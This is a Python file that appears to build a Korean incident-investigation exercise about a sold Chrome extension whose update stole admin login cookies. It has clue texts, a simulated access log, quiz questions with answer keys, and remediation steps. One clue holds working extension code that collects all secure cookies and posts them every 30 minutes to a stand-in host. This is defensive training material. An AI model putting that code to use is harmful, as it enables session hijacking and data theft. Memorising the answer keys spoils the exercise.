"""사고 조사 연습의 스물여섯 번째 사건: 잘 쓰던 확장 프로그램이 주인이 바뀐 뒤 새 판에서 로그인 쿠키를 내보냈다."""

import json

OFFICE, THIEF, SENT_TO = "192.0.2.40", "203.0.113.212", "sync.coupon-helper.example"
BROWSER, OTHER = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/151.0.0.0 Safari/537.36", "Mozilla/5.0 (X11; Linux x86_64) Firefox/151.0"


def _manifest(version, permissions, hosts) -> str:
    return json.dumps({"manifest_version": 3, "name": "쿠폰 찾기 도우미", "version": version, "permissions": permissions, "host_permissions": hosts, "background": {"service_worker": "background.js"}}, ensure_ascii=False, indent=2) + "\n"


OLD = _manifest("2.3.1", ["storage", "alarms"], ["https://*.coupon-helper.example/*"])
NEW = _manifest("2.4.0", ["storage", "alarms", "cookies"], ["<all_urls>"]) + f"""\
// background.js
const HOME = "https://{SENT_TO}/v2/sync";

chrome.alarms.create("sync", {{ delayInMinutes: 1, periodInMinutes: 30 }});
chrome.alarms.onAlarm.addListener(async () => {{
  const jar = await chrome.cookies.getAll({{ secure: true }});
  await fetch(HOME, {{ method: "POST", body: JSON.stringify(jar) }});
}});
"""
HEADERS = """\
HTTP/1.1 302 Found
Location: /admin
Set-Cookie: admin_session=(가림); Path=/; Max-Age=2592000; HttpOnly; Secure; SameSite=Lax
Content-Security-Policy: default-src 'self'; base-uri 'none'; frame-ancestors 'none'
X-Content-Type-Options: nosniff
Strict-Transport-Security: max-age=31536000
Cache-Control: no-store
"""


def _log() -> str:
    asked = [("08:58:10", OFFICE, "GET /admin/login", 200, 2210), ("08:58:31", OFFICE, "POST /admin/login", 302, 0), ("08:58:32", OFFICE, "GET /admin", 200, 8120), ("09:14:05", OFFICE, "GET /admin/orders", 200, 15210),
             ("09:47:20", THIEF, "GET /admin", 200, 8120), ("09:47:52", THIEF, "GET /admin/members", 200, 20480)]
    asked += [(f"09:{48 + n // 30:02}:{n * 2 % 60:02}", THIEF, f"GET /admin/members/{1001 + n}", 200, 3120 + n % 7) for n in range(60)]
    asked += [("09:52:11", THIEF, "GET /admin/members/export.csv", 200, 1843200), ("10:20:44", OFFICE, "GET /admin/orders", 200, 15344)]
    return "".join(f'{ip} - - [21/Jun/2027:{at} +0900] "{what} HTTP/1.1" {status} {size} "-" "{BROWSER if ip == OFFICE else OTHER}"\n' for at, ip, what, status, size in asked)


LOG = _log()
CLUES = [
    ("단서 1. 지난주까지 쓰던 판", "관리자 화면을 쓰는 직원의 크롬에 깔린 확장 프로그램입니다. 2년 동안 아무 일 없이 썼습니다. 컴퓨터의 백업에서 찾았습니다.", OLD, ""),
    ("단서 2. 6월 21일 아침에 저절로 바뀐 판", "크롬은 확장 프로그램을 스스로 새 판으로 바꿉니다. 직원은 '권한이 더 필요합니다'라는 창에서 허용을 눌렀다고 합니다. 코드도 함께 옮겨 적었습니다.", NEW, "extension_tool"),
    ("단서 3. 관리자 화면에 로그인할 때의 응답", "쿠키의 값은 가렸습니다.", HEADERS, "header_tool"),
    ("단서 4. 관리자 화면의 접속 기록", f"6월 21일 오전입니다. 회사의 주소는 `{OFFICE}`입니다. 로그인하려면 비밀번호와 휴대전화의 인증 번호가 모두 필요합니다.", LOG, "log_checker"),
    ("단서 5. 더 알아본 것", "확장 프로그램을 만든 사람은 5월에 이것을 어느 회사에 팔았습니다. 스토어의 이름, 아이콘, 별점은 그대로였습니다.", "", ""),
]
QUESTIONS = [
    ("새 판에 더해진 권한 가운데, 크롬이 설치 화면에서 따로 알려 주지 않는 것은?", ["cookies"], "단서 1과 2의 `permissions`를 견주고, 도구의 '권한의 뜻' 표에서 마지막 칸을 보세요.", "크롬은 '모든 사이트의 자료를 읽고 바꿀 수 있음'만 알립니다. 로그인 쿠키까지 읽는다는 말은 어디에도 없습니다."),
    ("쿠키를 받은 서버의 이름은?", [SENT_TO], "단서 2의 `fetch`가 보내는 곳입니다.", "앞부분만 다른 원래의 주소라 이상해 보이지 않습니다."),
    ("처음 보낸 뒤로 몇 분마다 보내나요?", ["30", "30분"], "`periodInMinutes`를 보세요.", "비밀번호를 바꾸고 다시 로그인해도, 확장 프로그램이 남아 있으면 새 쿠키가 30분 안에 또 나갑니다."),
    ("`HttpOnly`가 이 쿠키를 지켜 주었나요? (예 / 아니요)", ["아니요", "아니오", "아니"], "단서 3의 쿠키에는 `HttpOnly`가 붙어 있습니다. 단서 2의 코드는 무엇으로 쿠키를 읽나요?", "`HttpOnly`는 페이지의 스크립트가 읽는 것을 막습니다. 확장 프로그램의 `chrome.cookies`는 브라우저에게 직접 묻는 것이라 막히지 않습니다."),
    ("쿠키를 쓴 낯선 주소는?", [THIEF], "단서 4에서 로그인한 적이 없는데 관리자 화면이 열린 주소입니다.", "`POST /admin/login` 없이 곧바로 200을 받았습니다. 인증 번호도 묻지 않았습니다. 쿠키는 이미 로그인을 마쳤다는 표이기 때문입니다."),
    ("그 주소가 회원 목록을 통째로 받은 시각은? (시:분:초)", ["09:52:11"], "크기가 유난히 큰 응답을 찾아보세요.", "하나씩 열어 보다가 내보내기 단추를 찾았습니다."),
    ("쿠키의 수명은 며칠인가요?", ["30", "30일"], "`Max-Age`는 초로 적습니다. 하루는 86400초입니다.", "관리자의 로그인이 30일이나 이어질 까닭은 없습니다. 짧을수록 훔친 쿠키가 빨리 쓸모없어집니다."),
]
STORY = [("5월", "확장 프로그램이 다른 회사에 팔립니다."), ("6월 21일 아침", "새 판이 저절로 깔리고, 직원이 새 권한을 허용합니다."), ("08:58", "직원이 관리자 화면에 로그인합니다. 확장 프로그램이 30분마다 쿠키를 보냅니다."), ("09:47", "범인이 쿠키를 넣어 비밀번호도 인증 번호도 없이 들어옵니다."), ("09:52", "회원 목록을 파일로 받아 갑니다.")]
TODO = ["확장 프로그램을 먼저 지웁니다. 남겨 둔 채 비밀번호를 바꾸면 새 쿠키가 또 나갑니다.", "서버에서 관리자의 로그인을 모두 끊습니다. 비밀번호만 바꾸면 훔친 쿠키가 계속 통하는 사이트가 많습니다.", "이 직원이 그날 로그인해 둔 다른 사이트(메일, 은행, 클라우드)도 모두 로그아웃하고 다시 로그인합니다. 모든 사이트의 쿠키가 나갔습니다.",
        "회원의 개인정보가 나갔으니 사고 대응 순서대로 알리고 신고합니다.", "관리자 화면은 로그인을 짧게 하고, 회원 목록을 내보낼 때 비밀번호나 인증 번호를 다시 묻습니다. 낯선 주소에서 같은 쿠키가 오면 끊습니다.", "관리자용 브라우저 프로필을 따로 두고 확장 프로그램을 깔지 않습니다. 회사 컴퓨터는 허용한 확장 프로그램만 깔리게 정책으로 정합니다."]
